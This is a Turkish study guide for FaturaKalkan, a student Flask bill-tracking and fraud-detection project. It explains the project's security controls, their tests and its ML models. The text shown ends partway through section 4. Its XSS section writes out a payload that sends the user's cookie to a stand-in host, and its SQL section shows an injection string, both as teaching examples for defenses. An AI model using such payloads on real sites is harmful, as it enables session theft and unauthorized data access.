# FaturaKalkan — Öğrenme Dokümanı

> Bu doküman, projeyi **sunacak ve hocanın sorularını cevaplayacak** iki öğrenci için yazıldı. Python'u bildiğinizi, ama Flask, web güvenliği ve makine öğrenmesinde deneyiminizin az olduğunu varsayıyor. Her konuda **ne, neden, nasıl** sorularına cevap verir ve projedeki gerçek dosyaları gösterir.
>
> Önerilen okuma sırası: 1 → 2 → 3 → 4 → 9 (sorular) → 8 (sunum). Kod bölümünü (6) dosyaları yanınızda açarak okuyun.

## İçindekiler
1. [Genel bakış](#1-genel-bakış)
2. [Bir isteğin yolculuğu](#2-bir-isteğin-yolculuğu)
3. [Güvenlik](#3-güvenlik)
4. [Tespit sistemi](#4-tespit-sistemi)
5. [Saldırı simülasyonu](#5-saldırı-simülasyonu)
6. [Kritik kodun incelemesi](#6-kritik-kodun-incelemesi)
7. [Kavram sözlüğü](#7-kavram-sözlüğü)
8. [Sunum önerisi](#8-sunum-önerisi)
9. [Olası hoca soruları](#9-olası-hoca-soruları)
10. [Bilinen eksikler ve dürüst değerlendirme](#10-bilinen-eksikler-ve-dürüst-değerlendirme)

---

## 1. Genel bakış

### Ne yapıyor?
FaturaKalkan, kişinin **faturalarını** (elektrik, su, doğalgaz, internet, telefon, kira) ve **gelir-gider işlemlerini** takip ettiği bir web uygulamasıdır. Bunu yaparken iki şeyi gösterir:

1. **Güvenli yazılım:** 14 güvenlik gereksinimi (G1–G14) uygulanmış ve her biri otomatik testle kanıtlanmıştır.
2. **Akıllı tespit:** Kurallar + makine öğrenmesi ile şüpheli işlemleri, anormal faturaları ve giriş saldırılarını bulur; her uyarıda **neden** şüpheli bulunduğunu açıklar.

### Nasıl çalıştırılır?
- Windows: `baslat.bat` dosyasına çift tıklayın. macOS/Linux: `./baslat.sh`.
- İlk çalıştırma birkaç dakika sürer: sanal ortam (`.venv`) kurulur, paketler yüklenir, sentetik veri üretilir, model eğitilir, demo veritabanı oluşturulur. Sonraki açılışlar saniyeler sürer.
- Tarayıcı `http://127.0.0.1:5000` adresinde açılır. Giriş: `demo` / `Fatura!Takip2026` (admin: `admin` / `Kalkan!Yonetim2026`).

Elle yapmak isterseniz (`.venv` etkinken):
```bash
python -m ml.generate_data --seed 42   # sentetik veri
python -m ml.train                     # model eğitimi  (~1 dk)
python -m ml.evaluate                  # metrikler ve grafikler → reports/
python -m scripts.demo_verisi          # demo kullanıcılar ve veriler
python run.py                          # uygulama
pytest                                 # 82 otomatik test
python -m scripts.saldiri_simulasyonu  # saldırı simülasyonu → reports/saldiri_simulasyonu.md
```

### Klasör yapısı
```
app/                    Flask uygulaması
  __init__.py           create_app(): uygulamayı kurar (blueprint'ler, hata sayfaları, güvenlik katmanı)
  config.py             Tüm eşikler ve sabitler (5 deneme, 15 dk kilit, kural eşikleri...)
  models.py             Veritabanı tabloları (SQLAlchemy ORM)
  forms.py              Formlar ve doğrulama (Flask-WTF → CSRF token otomatik)
  services.py           İş mantığı (fatura ödeme, CSV içe/dışa aktarma, panel hesapları)
  security/             passwords, crypto, totp, uploads, audit, headers, decorators
  detection/            login_monitor, features, rules, model, engine
  blueprints/           Sayfalar: auth, dashboard, invoices, transactions, reports, alerts, admin
  templates/, static/   HTML şablonları, CSS/JS (Bootstrap ve Chart.js yerel, CDN yok)
ml/                     generate_data.py, dataset.py, train.py, evaluate.py
models/                 fraud_model.joblib (eğitilmiş model paketi)
reports/                metrics.md/json, scenario_detection.md, error_analysis.md, figures/, saldiri_simulasyonu.md
scripts/                demo_verisi.py, saldiri_simulasyonu.py, ekran_goruntuleri.py
tests/                  pytest testleri
instance/               (git'e girmez) veritabanı, gizli anahtar, Fernet anahtarı, şifreli yüklemeler
docs/                   mimari.md, RAPOR_MATERYALLERI.md, LEARNING.md, ekran_goruntuleri/
```

**Neden bu yapı?** Her klasörün tek bir sorumluluğu var: `security/` "nasıl korunuyoruz", `detection/` "nasıl tespit ediyoruz", `blueprints/` "hangi sayfalar var". Bir soru geldiğinde hangi dosyaya bakacağınızı hemen bilirsiniz.

---

## 2. Bir isteğin yolculuğu

Senaryo: `demo` kullanıcısı giriş yapıyor, sonra yeni bir elektrik faturası ekliyor.

### 2.1 Giriş (POST /login)
1. **Tarayıcı** `/login` sayfasını ister. Flask `auth.login` fonksiyonunu çalıştırır, `LoginForm` şablona konur. Şablon, formun içine gizli bir **CSRF token** yazar.
2. Kullanıcı formu gönderir → `POST /login` (kullanıcı adı, parola, csrf_token).
3. **`before_request` katmanı** (`app/security/headers.py`): oturum zaman aşımını kontrol eder.
4. **IP engeli kontrolü** (`_block_if_ip_blocked`): bu IP password spraying yüzünden engelliyse 429 döner.
5. **Form doğrulama** (`form.validate_on_submit()`): CSRF token yoksa/yanlışsa istek reddedilir.
6. **Kimlik kontrolü** (`_check_credentials`, `app/blueprints/auth.py`):
   - Kullanıcı ORM ile bulunur (parametreli sorgu → SQL injection yok).
   - Parola **Argon2id** ile doğrulanır. Kullanıcı yoksa bile **sahte bir hash** doğrulanır (süre farkı olmasın).
   - Başarısızsa `login_monitor.handle_failure` çağrılır: deneme `login_attempts` tablosuna yazılır, brute-force ve spraying kuralları değerlendirilir, denetim kaydına `login_failed` eklenir.
7. **Süre eşitleme** (`_equalize_response_time`): cevap en az 0,35 sn sürer. Böylece "kullanıcı var mı?" sorusu süreden anlaşılamaz.
8. Başarılıysa: 2FA açıksa `/login/2fa`'ya yönlendirilir; değilse `_finish_login`: **oturum temizlenir ve yeniden oluşturulur** (session fixation koruması), `login_success` denetim kaydı yazılır, yeni bir IP'den giriş ise bilgi uyarısı oluşur.
9. Tarayıcıya `302 → /` ve `HttpOnly; SameSite=Lax` oturum çerezi döner.
10. **`after_request` katmanı** her cevaba güvenlik başlıklarını ekler (CSP, X-Frame-Options...).

### 2.2 Fatura ekleme (POST /invoices/new)
1. `@login_required` oturum çerezini kontrol eder; giriş yoksa `/login`'e yönlendirir.
2. `InvoiceForm` doğrulanır: CSRF, tür beyaz listede mi, tutar pozitif ve makul mü (`MoneyField` → `Decimal`), tarihler mantıklı mı.
3. `_save()` → `services.fill_invoice()`: alanlar modele kopyalanır; **abone numarası Fernet ile şifrelenir** (`subscriber_no_encrypted`). `invoice.user_id = current_user.id` — kullanıcı id'si formdan değil oturumdan gelir.
4. Ek dosya varsa `uploads.save_encrypted()`: uzantı + dosya imzası + boyut kontrolü, rastgele UUID ad, Fernet ile şifreli olarak `instance/uploads/` klasörüne yazılır.
5. `db.session.flush()` → faturaya id atanır (henüz commit yok).
6. **Tespit motoru** `analyze_invoice()` (`app/detection/engine.py`):
   - Kullanıcının tüm faturaları DataFrame'e çevrilir → `invoice_features()` ile **eğitimdekiyle aynı** özellikler hesaplanır.
   - Kurallar (R5, R6) çalışır, Random Forest olasılık verir.
   - Hibrit karar: kural tetiklendiyse **veya** olasılık ≥ 0,40 → `is_flagged=True`, risk skoru ve gerekçeli **Alert** oluşturulur.
7. `log_event("invoice_created")` → hash zincirine yeni halka eklenir.
8. `db.session.commit()` → hepsi **tek işlemde (transaction)** kaydedilir. Bir adım hata verirse hiçbiri kaydedilmez.
9. `302 → /invoices/<id>`. Detay sayfası Jinja2 ile çizilir; notlar gibi kullanıcı metinleri **otomatik kaçışlanır** (XSS yok); abone numarası maskelenmiş gösterilir (`****1234`).

```mermaid
sequenceDiagram
  participant B as Tarayıcı
  participant F as Flask (invoices.create)
  participant S as services / uploads
  participant E as engine.analyze_invoice
  participant DB as SQLite
  B->>F: POST /invoices/new (+csrf_token)
  F->>F: login_required, CSRF, form doğrulama
  F->>S: fill_invoice (abone no → Fernet), attach_file
  F->>E: özellikler → kurallar + RF → hibrit karar
  E-->>F: risk skoru, gerekirse Alert
  F->>DB: audit log + commit (tek transaction)
  F-->>B: 302 → /invoices/<id>
```

---

## 3. Güvenlik

Her alt başlık: **saldırı nasıl çalışır → projede nasıl önlendi → hangi test doğrular.** Testler `tests/test_auth_security.py` ve `tests/test_alerts_admin.py` içindedir.

### G1 — Parola saklama ve politika (Argon2id)
**Saldırı:** Veritabanı sızarsa saldırgan parola özetlerini (hash) ele geçirir ve çevrimdışı olarak milyarlarca tahmin dener. MD5/SHA-256 gibi **hızlı** hash'ler GPU ile saniyede milyarlarca kez hesaplanabilir.

**Argon2 sıfırdan:** Hash fonksiyonu tek yönlüdür: `parola → özet` kolay, `özet → parola` imkânsız; tek yol tahmin etmektir. Argon2id, her tahmini **bilerek pahalı** yapar: hem zaman (birkaç tur) hem **bellek** (onlarca MB) ister. GPU'larda çok çekirdek vardır ama çekirdek başına bellek azdır; bellek-yoğun fonksiyon bu avantajı yok eder. Ayrıca her parolaya rastgele bir **salt** eklenir: iki kullanıcı aynı parolayı seçse bile hash'leri farklıdır ve önceden hesaplanmış tablolar (rainbow table) işe yaramaz. Hash metninin içinde algoritma, parametreler ve salt saklanır:
```
$argon2id$v=19$m=65536,t=3,p=4$<salt>$<özet>
```
**Projede:** `app/security/passwords.py` → `PasswordHasher()` (argon2-cffi varsayılanı Argon2id). Politika: ≥10 karakter, büyük/küçük harf, rakam; en yaygın 1000 parola listesinde olmamalı (`Password2026!` gibi "kök + rakam" denemeleri de yakalanır); kullanıcı adını içermemeli.

**Testler:** `test_password_stored_as_argon2id_not_plaintext`, `test_password_policy_rejects_weak_passwords`, `test_register_rejects_weak_password_and_accepts_strong`.

### G2 — Brute-force
**Saldırı:** Tek bir hesaba çok sayıda parola denemek.

**Projede:** `app/detection/login_monitor.py` → `check_brute_force`. 10 dakikada 5 başarısız deneme → hesap **15 dk kilitlenir** ve "brute_force" uyarısı oluşur. Kilitliyken doğru parola da reddedilir. Hata mesajı her zaman aynıdır: *"Kullanıcı adı veya parola hatalı."* Cevap süresi sabittir (sahte hash + 0,35 sn alt sınır) → saldırgan kullanıcı adının var olup olmadığını anlayamaz (**user enumeration** önlenir). Denemeler farklı IP'lerden gelse bile (dağıtık saldırı) sayaç hesap bazlı olduğu için kilit devreye girer.

**Testler:** `test_account_locked_after_five_failures_even_with_correct_password`, `test_unknown_and_wrong_password_give_same_message`, `test_constant_response_time`, `test_distributed_brute_force_locks_account`.

### G3 — Password spraying
**Saldırı:** Hesap kilidine takılmamak için **çok sayıda hesaba az sayıda yaygın parola** denemek (ör. 100 kullanıcıya `Yaz2026!`). Hesap başına deneme sayısı düşük kaldığı için G2 yakalamaz.

**Projede:** `check_password_spraying`: aynı IP'den 10 dakikada **5 farklı kullanıcı adına** başarısız deneme → IP **30 dk engellenir** (`blocked_ips` tablosu) + uyarı. Admin "Güvenlik izleme" sayfasından engeli kaldırabilir.

**Testler:** `test_password_spraying_blocks_ip`, `test_admin_unblock_ip`.

### G4 — İki faktörlü doğrulama (TOTP)
**Saldırı:** Parola çalınsa (phishing, sızıntı, tekrar kullanım) hesap ele geçirilir.

**TOTP sıfırdan (RFC 6238):** Kurulumda sunucu rastgele bir **gizli anahtar** üretir ve QR kod ile telefondaki uygulamaya (Google Authenticator) verir. Sonra iki taraf da bağımsız olarak hesaplar:
```
adım = floor(şu_anki_unix_zamanı / 30)
kod  = HMAC-SHA1(gizli_anahtar, adım) → kısaltılır → 6 hane
```
Kod 30 saniyede bir değişir; parolayı bilen saldırgan telefon olmadan giremez.

**Projede:** `app/security/totp.py` (pyotp). Gizli anahtar veritabanında **Fernet ile şifreli** durur. Kurulumda kullanıcı kodu doğrulamadan 2FA açılmaz. `valid_window=1` → saat kaymasına ±30 sn tolerans. Ayrıca daha önce görülmemiş IP'den girişte "Yeni bir konumdan giriş" bilgi uyarısı oluşur.

**Testler:** `test_totp_setup_and_login`, `test_new_login_location_alert`.

### G5 — Oturum güvenliği
**Saldırılar:** *Session fixation* (saldırgan kurbana kendi bildiği bir oturum kimliğini kullandırır), çerez hırsızlığı (XSS ile `document.cookie`), açık bırakılmış bilgisayar.

**Projede:** Girişte `session.clear()` → eski oturumdaki her şey atılır. Çerez `HttpOnly` (JavaScript okuyamaz), `SameSite=Lax` (başka sitelerden gelen POST isteklerine eklenmez). 30 dakika hareketsizlikte oturum kapanır (`session["last_seen"]`). HTTPS ile yayınlanırsa `SESSION_COOKIE_SECURE=1`.

**Testler:** `test_session_cookie_flags`, `test_session_regenerated_on_login`, `test_idle_timeout_logs_out`.

### G6 — CSRF
**Saldırı:** Kullanıcı FaturaKalkan'da girişliyken kötü niyetli bir siteyi açar. O site gizlice `POST /invoices/5/delete` formunu gönderir. Tarayıcı çerezi otomatik eklediği için sunucu isteği kullanıcıdan gelmiş sanar.

**Önlem sıfırdan:** Sunucu her forma oturuma bağlı, tahmin edilemez bir **token** koyar. Kötü niyetli site bu token'ı bilemez (başka sitenin sayfasını okuyamaz — tarayıcının *same-origin policy*'si). Token'sız veya yanlış token'lı POST → **400**. Ek olarak, durum değiştiren hiçbir işlem GET ile yapılmaz (çıkış bile POST'tur; GET → 405).

**Projede:** Flask-WTF `CSRFProtect` (`app/extensions.py`), tüm formlar `FlaskForm`.

**Testler:** `test_post_without_csrf_token_rejected`, `test_post_with_csrf_token_accepted_and_logout_requires_token`.

### G7 — SQL injection
**Saldırı:** Kullanıcı girdisi SQL metnine yapıştırılırsa:
```python
sql = f"SELECT * FROM users WHERE username = '{girdi}'"   # YANLIŞ
# girdi = "' OR '1'='1"  →  WHERE username = '' OR '1'='1'  → herkes döner
```
**Önlem:** **Parametreli sorgu**: SQL metni ve veri ayrı gönderilir; veritabanı veriyi asla komut olarak yorumlamaz. Projede tüm sorgular SQLAlchemy ORM ile yazıldı, ham SQL yok:
```python
Invoice.query.filter(Invoice.provider.ilike(f"%{arama}%"))   # f-string burada SQL değil, parametre değeri
```
**Testler:** `test_sql_injection_in_login_has_no_effect`, `test_sql_injection_in_search_boxes`, `test_no_string_formatted_sql_in_code` (kodda string birleştirmeli SQL olmadığını tarar).

### G8 — XSS ve CSP
**Saldırı (stored XSS):** Saldırgan fatura notuna `<script>fetch('https://kotu.site?c='+document.cookie)</script>` yazar. Sayfa bunu HTML olarak basarsa, sayfayı açan herkesin tarayıcısında çalışır.

**Önlem 1 — kaçışlama:** Jinja2 kullanıcı verisindeki `<` → `&lt;`, `>` → `&gt;` yapar; tarayıcı metni gösterir ama çalıştırmaz. Projede `|safe` filtresi hiç kullanılmadı (test bunu kontrol eder). Ekran görüntüsü: `docs/ekran_goruntuleri/10_xss_kacislama.png`.

**Önlem 2 — CSP (Content Security Policy):** Sunucu tarayıcıya "bu sayfada yalnızca kendi alan adımdaki script dosyaları çalışabilir" der:
```
default-src 'self'; script-src 'self'; style-src 'self'; img-src 'self' data:;
object-src 'none'; base-uri 'self'; form-action 'self'; frame-ancestors 'none'
```
Satır içi `<script>` yasak olduğu için, kaçışlamada bir hata olsa bile enjekte edilen script **çalışmaz**. Bu yüzden projede hiç satır içi script yok; grafik verisi `<script type="application/json">` içinde (çalıştırılmayan veri) taşınıp `static/js/charts.js` tarafından okunur. Buna **katmanlı savunma (defense in depth)** denir.

**Testler:** `test_stored_xss_in_notes_is_escaped`, `test_no_safe_filter_in_templates`, `test_no_inline_scripts_in_pages`.

### G9 — IDOR (Insecure Direct Object Reference)
**Saldırı:** `demo` kullanıcısı `/invoices/61` adresinde kendi faturasını görür; adresi `/invoices/1` yapar. Sunucu yalnızca "giriş yapmış mı?" diye bakıp "bu fatura **onun** mu?" diye bakmazsa başkasının faturası görünür.

**Projede:** Her kayıt sorgusu sahibine göre filtrelenir:
```python
def get_own_invoice(invoice_id):
    invoice = Invoice.query.filter_by(id=invoice_id, user_id=current_user.id).first()
    if invoice is None:
        abort(404)        # 403 değil 404: kaydın var olduğu bile sızdırılmaz
```
Admin sayfaları `@admin_required` ile korunur → 403.

**Testler:** `test_idor_other_users_invoice_returns_404`, `test_idor_other_users_transaction_returns_404`, `test_alert_idor`, `test_non_admin_gets_403_on_admin_pages`.

### G10 — Güvenli dosya yükleme
**Saldırılar:** `virus.exe` dosyasını `fatura.pdf` diye yüklemek; `../../app/__init__.py` gibi adla sunucu dosyalarının üzerine yazmak (path traversal); çok büyük dosyayla diski doldurmak; yüklenen HTML/SVG'nin tarayıcıda çalışması.

**Projede:** `app/security/uploads.py` — beyaz liste (pdf/png/jpg/jpeg), **dosya imzası** (PDF `%PDF-` ile, PNG `\x89PNG` ile başlar; `.exe` dosyası `MZ` ile başladığı için reddedilir), en fazla 5 MB, diskteki ad rastgele UUID (`3f9a...c1.bin`), dosya `static/` dışında ve **şifreli**; indirme `Content-Disposition: attachment` ile ve yalnızca sahibine. Ayrıntı: Bölüm 6.2.

**Testler:** `test_exe_renamed_to_pdf_rejected`, `test_extension_signature_mismatch_rejected`, `test_oversized_file_rejected`, `test_path_traversal_name_not_used_on_disk`, `test_valid_pdf_upload_is_encrypted_on_disk_and_downloadable`.

### G11 — Hassas veri şifreleme (Fernet)
**Fernet sıfırdan:** Simetrik şifreleme: aynı anahtar şifreler ve çözer. Fernet bir "tarif"tir: **AES-128-CBC** ile şifreler, sonra **HMAC-SHA256** ile imzalar. Çözerken önce imza kontrol edilir; şifreli veri bir bit bile değiştirilmişse çözme reddedilir (**bütünlük**). Her şifrelemede rastgele IV kullanılır, yani aynı abone numarası iki kez şifrelenince farklı çıktı verir.

**Projede:** `app/security/crypto.py`. Abone numaraları, 2FA gizli anahtarları ve yüklenen dosyalar şifreli. Anahtar `instance/fernet.key` dosyasında (git'e girmez), ilk çalıştırmada üretilir. Denetim kayıtlarına parola, token, abone no gibi alanlar asla yazılmaz (`_FORBIDDEN_KEYS`).

**Testler:** `test_subscriber_number_encrypted_at_rest`, `test_keys_live_in_instance_folder`, `test_audit_log_never_contains_passwords`.

### G12 — Güvenlik başlıkları ve hata sayfaları
`X-Frame-Options: DENY` ve CSP `frame-ancestors 'none'` → sayfa başka bir sitenin içine gömülemez (**clickjacking**: görünmez iframe'deki "Sil" düğmesine tıklatma). `X-Content-Type-Options: nosniff` → tarayıcı dosya türünü tahmin etmez. `Referrer-Policy: same-origin` → adres başka sitelere sızmaz. Debug kapalı; 500 hatasında stack trace gösterilmez.

**Testler:** `test_security_headers_present_on_every_response`, `test_error_pages_hide_internals`.

### G13 — Değiştirilemez denetim kaydı (hash zinciri)
**Saldırı:** Sisteme sızan biri izlerini silmek için log kayıtlarını değiştirir veya siler.

**Hash zinciri sıfırdan:** Her kayıt, bir önceki kaydın hash'ini içerir:
```
kayıt1: prev = 000...0    hash1 = SHA256(prev + içerik1)
kayıt2: prev = hash1      hash2 = SHA256(hash1 + içerik2)
kayıt3: prev = hash2      hash3 = SHA256(hash2 + içerik3)
```
Biri kayıt2'nin içeriğini değiştirirse, yeniden hesaplanan hash2 kayıtlı değerle tutmaz. Kayıt2'yi silerse kayıt3'ün `prev` değeri kayıt1'in hash'iyle tutmaz. Admin **"Bütünlüğü doğrula"** düğmesine bastığında `verify_chain()` zinciri baştan sona yeniden hesaplar ve **ilk bozuk kaydı** gösterir (`docs/ekran_goruntuleri/31_admin_denetim_kaydi_bozuk.png`). Sınırı için Bölüm 6.3'e bakın.

**Testler:** `test_audit_chain_detects_tampering`, `test_audit_chain_detects_deletion`, `test_admin_verify_button`.

### G14 — Yetki yükseltme
Rol değişikliği yalnızca admin tarafından, ayrı bir POST + CSRF ile yapılır; rol alanı hiçbir kullanıcı formunda yoktur (kayıt formuna `role=admin` eklemek işe yaramaz). Admin kendi rolünü değiştiremez ve kendini kilitleyemez (son admin'in kazara kaybolmaması için). Her rol değişikliği denetim kaydına yazılır.

**Testler:** `test_admin_can_change_role_but_not_own`, `test_non_admin_gets_403_on_admin_pages`.

---

## 4. Tespit sistemi

### 4.1 Neden sentetik veri?
Gerçek banka verisi kişisel veridir (KVKK); elde edilemez ve paylaşılamaz. Ayrıca gerçek veride "hangisi dolandırıcılık?" etiketi çoğu zaman eksiktir. `ml/generate_data.py` 80 kullanıcı (öğrenci/çalışan/aile) için bir yıllık işlem ve fatura üretir. Her kullanıcının şehri, maaş günü, favori işyerleri, kategoriye göre saat alışkanlıkları ve yıllık seyahatleri vardır. Sonra bilinen senaryolarla dolandırıcılık **enjekte edilir** ve etiketlenir (`is_fraud=1`, `scenario=...`). `--seed 42` ile her çalıştırmada birebir aynı veri çıkar (test bunu doğrular).

Modeli "kandırmak" için **zor negatifler** de eklendi: meşru gece harcaması (seyahatte), meşru AVM turu (1–2 saatte 3–6 işlem), meşru yeni alıcıya büyük havale. Dolandırıcılığın bir kısmı da **sinsi** üretildi (ör. çalıntı kart harcamalarının %30'u kendi şehrinde, gündüz). Bunlar olmasaydı problem çok kolay olurdu ve metrikler anlamsız derecede yüksek çıkardı (ilk denemede F1 0,98 çıktı; bu "fazla iyi" sonuç bir uyarı işaretiydi).

Sonuç: 64.481 işlem (%2,66'sı dolandırıcılık), 3.433 fatura (%3,06'sı dolandırıcılık).

### 4.2 Özellikler (features)
Model ham işlemi değil, işlemden türetilmiş **sayıları** görür. `app/detection/features.py` (21 işlem + 18 fatura özelliği). En önemlileri:

| Özellik | Ne anlatır | Hangi dolandırıcılığa işaret eder |
|---|---|---|
| `amount_ratio_to_user_median` | Bu tutar, kişinin son 90 gündeki medyan harcamasının kaç katı | Çalıntı kart, hesap ele geçirme |
| `tx_count_last_1h`, `minutes_since_prev_tx` | Hız (velocity) | Ani harcama patlaması |
| `small_online_count_last_10m` | 10 dk'da ≤20 TL online işlem sayısı | Kart testi |
| `same_merchant_same_amount_last_10m` | Aynı yer + aynı tutar | Mükerrer çekim |
| `is_new_merchant`, `is_different_city`, `is_night` | Bağlam | Hesap ele geçirme, çalıntı kart |
| `amount_ratio_to_provider_median` | Fatura / aynı sağlayıcının son 6 faturasının medyanı | Şişirilmiş fatura |
| `is_new_provider` | Daha önce görülmemiş sağlayıcı | Sahte fatura |

**İki kritik tasarım kararı:**
1. **Geleceğe bakmamak:** Her işlemin özellikleri yalnızca **ondan önceki** işlemlerle hesaplanır. Gerçek hayatta bir işlem geldiğinde gelecekteki işlemleri bilemeyiz; eğitimde bilirsek model gerçekte olmayan bir bilgiyle öğrenir (**veri sızıntısı**). Test: `test_features_only_look_at_the_past`.
2. **Aynı fonksiyon hem eğitimde hem uygulamada:** `ml/train.py` ve `app/detection/engine.py` aynı `transaction_features()`'ı çağırır. İki ayrı kod olsaydı küçük farklar modelin canlıda yanlış çalışmasına yol açardı (*training-serving skew*).

**Neden medyan, ortalama değil?** Örnek: geçmiş harcamalar 50, 60, 40, 55, 5000 TL. Ortalama 1041 TL (tek büyük harcama her şeyi bozuyor), medyan 55 TL. Medyan aykırı değerlere **dayanıklıdır (robust)**.

**Robust z-skoru (kategori içi sapma):** `(değer − medyan) / (1,4826·MAD + 0,05·medyan + 1)`. Örnek: Market geçmişi [100, 120, 80, 110, 90] → medyan 100; mutlak sapmalar [0, 20, 20, 10, 10] → MAD 10. 500 TL'lik market harcaması: (500−100) / (14,8 + 5 + 1) = 400 / 20,8 ≈ **19,2** → çok sıra dışı. (Paydadaki küçük eklemeler, geçmiş hep aynı tutarsa sıfıra bölmeyi önler.)

### 4.3 Kurallar (R1–R7)
`app/detection/rules.py`. Kurallar **açıklanabilir** ve **deterministiktir**: her tetiklendiğinde insanın okuyacağı bir cümle döner.

| Kural | Koşul | Senaryo |
|---|---|---|
| R1 | Gece (00–06) + farklı şehir + ≥5× kişisel medyan | Çalıntı kart |
| R2 | 1 saatte ≥5 işlem ve toplam ≥4× günlük normal | Ani harcama patlaması |
| R3 | 10 dk'da ≥4 adet ≤20 TL online işlem | Kart testi |
| R4 | Aynı işyeri + aynı tutar 10 dk içinde | Mükerrer çekim |
| R5 | Fatura > 2,5× sağlayıcı medyanı | Şişirilmiş fatura |
| R6 | Aynı türde düzenli faturası varken yeni sağlayıcı | Sahte fatura |
| R7 (ek) | Yeni alıcıya havale, ≥8× medyan ve ≥5.000 TL | Hesap ele geçirme |

Kuralların sorunu: eşikler katıdır. 4 değil 3 küçük işlem yapan kart testçisini R3 kaçırır. Kural motoru tek başına F1 0,64 aldı.

### 4.4 Modeller (sezgisel)
**Logistic Regression (LR):** Her özelliğe bir ağırlık verir, ağırlıklı toplamı **sigmoid** ile 0–1 arası olasılığa çevirir: `p = 1 / (1 + e^-(w1·x1 + w2·x2 + ... + b))`. Basit ve yorumlanabilir ama **doğrusal**: "küçük tutar **ve** online **ve** kısa aralık" gibi birlikte anlam kazanan koşulları iyi yakalayamaz. Sonuç: recall yüksek (0,93) ama precision düşük (0,38) — çok yanlış alarm.

**Random Forest (RF):** Bir **karar ağacı** "tutar oranı > 6,2 mi? → evet → gece mi? → ..." gibi sorularla veriyi böler. Tek ağaç eğitim verisini ezberler (aşırı öğrenme). Random Forest, her biri verinin rastgele bir örneği ve her bölmede rastgele özellik alt kümesiyle eğitilmiş **200 ağacın oylaması**dır. Tek tek hatalı ağaçların hataları birbirini götürür ("kalabalığın bilgeliği"). Doğrusal olmayan ilişkileri ve etkileşimleri yakalar. Ana modelimiz bu (F1 0,895, ROC-AUC 0,992).

**Isolation Forest (IF):** **Etiket kullanmaz** (denetimsiz). Fikir: veriyi rastgele özellik ve rastgele eşiklerle bölmeye devam edersen, **anormal noktalar çok az bölmeyle yalnız kalır**; normal noktalar kalabalığın içinde olduğu için çok bölme gerekir. Ortalama yol uzunluğu kısa olan nokta anormaldir. Avantajı: daha önce hiç görülmemiş saldırıları da bulabilir. Dezavantajı: "anormal" ≠ "dolandırıcılık" (seyahatteki meşru harcama da anormaldir) ve tek başına normal görünen dolandırıcılığı (mükerrer çekim) hiç yakalayamaz (%0).

**Random Forest vs Isolation Forest:** RF denetimlidir — "dolandırıcılık neye benzer?" sorusunu etiketlerden öğrenir. IF denetimsizdir — yalnızca "bu nokta diğerlerine benziyor mu?" sorusuna bakar.

### 4.5 Hibrit karar
```
şüpheli = (herhangi bir kural tetiklendi)  VEYA  (RF olasılığı ≥ eşik)
risk    = max(p, 0,60 + 0,15 × (kural sayısı − 1))    # ör. 2 kural → en az 0,75
```
Neden VEYA? Kurallar, modelin kaçırabileceği net vakalar için bir **güvenlik ağı** ve **açıklama** sağlar; model, kuralların katılığını telafi eder. Uyarıda kural metinleri, model olasılığı ve **en etkili özellikler** (önem × normal sınıftan sapma) birlikte gösterilir.

### 4.6 Eğitim-test ayrımı ve cross-validation
- **Stratified %70/%30 bölme** (`random_state=42`): Her iki parçada dolandırıcılık oranı aynı (%2,66) kalır. Stratify olmasa test setine şans eseri çok az dolandırıcılık düşebilirdi.
- **Test seti kutsaldır:** Model seçimi, hiperparametre ve eşik seçiminde **hiç** kullanılmaz; yalnızca en sonda bir kez raporlama için kullanılır. Aksi hâlde test skoru iyimser olur.
- **5-fold cross-validation:** Eğitim seti 5 parçaya bölünür; 4'üyle eğit, 1'iyle doğrula, 5 kez tekrarla, ortalamayı al. Tek bir bölmenin şansına bağlı kalmayız ve **standart sapma** ile sonucun ne kadar kararlı olduğunu görürüz (RF F1 0,882 ± 0,008 → oldukça kararlı).
- **GridSearchCV:** 2×2×2 = 8 hiperparametre kombinasyonunun her biri 5-fold CV ile denendi (40 eğitim). En iyisi: 200 ağaç, derinlik sınırı yok, yaprak başına en az 1 örnek.

### 4.7 Dengesiz veri ve accuracy tuzağı
Test setinde 19.020 işlemin yalnızca 505'i dolandırıcılık. **Her şeye "normal" diyen** sahte model:
```
accuracy = 18.515 / 19.020 = 0,9734   (%97,3 "başarı"!)
recall   = 0 / 505 = 0                (tek bir dolandırıcılık yakalanmadı)
```
Bu yüzden accuracy bu problemde **anlamsızdır**. Önlemler: `class_weight='balanced'` (az olan sınıfın hatalarına daha çok ceza), precision/recall/F1/PR-AUC raporlamak.

### 4.8 Metrikler — 10 işlemlik elle hesap
10 işlem olsun. Gerçekte dolandırıcılık olanlar: **T3, T7, T9**. Modelin şüpheli dedikleri: **T3, T5, T7, T8**.

|  | Gerçek: dolandırıcılık | Gerçek: normal |
|---|---|---|
| **Tahmin: şüpheli** | TP = 2 (T3, T7) | FP = 2 (T5, T8) |
| **Tahmin: normal** | FN = 1 (T9) | TN = 5 (T1, T2, T4, T6, T10) |

- **Accuracy** = (TP+TN)/hepsi = (2+5)/10 = **0,70**
- **Precision** = TP/(TP+FP) = 2/4 = **0,50** → "Şüpheli dediklerimin yarısı gerçekten dolandırıcılık." (Yanlış alarm ne kadar?)
- **Recall** = TP/(TP+FN) = 2/3 = **0,667** → "Gerçek dolandırıcılıkların üçte ikisini yakaladım." (Ne kadarını kaçırdım?)
- **F1** = 2·P·R/(P+R) = 2·0,5·0,667/1,167 = **0,571** → İkisinin harmonik ortalaması; biri çok düşükse F1 de düşük olur.

**Projedeki gerçek hibrit sonuç:** TP 455, FP 91, FN 50 → Precision 455/546 = **0,833**, Recall 455/505 = **0,901**, F1 **0,866**.

**Precision mı recall mı önemli?** Dolandırıcılığı kaçırmak (FN) para kaybıdır; yanlış alarm (FP) kullanıcıyı rahatsız eder ve uyarılara güveni azaltır. Banka için genelde recall daha kritiktir ama precision çok düşerse kullanıcılar uyarıları görmezden gelir ("alarm yorgunluğu").

### 4.9 ROC eğrisi ve ROC-AUC
Model bir **olasılık** verir; "şüpheli" kararı bir **eşiğe** bağlıdır. Eşiği 1'den 0'a indirdikçe daha çok işlem şüpheli sayılır:
- **TPR (recall)** = yakalanan dolandırıcılık oranı (y ekseni)
- **FPR** = FP/(FP+TN) = yanlış alarm alan normal işlem oranı (x ekseni)

Her eşik bir noktadır; noktaları birleştirince ROC eğrisi çıkar (`reports/figures/roc_curves.png`).
**Nasıl okunur:** Sol üst köşe (FPR=0, TPR=1) mükemmeldir. Köşegen (y=x) yazı-tura modelidir. Eğri sol üst köşeye ne kadar yakınsa o kadar iyi.
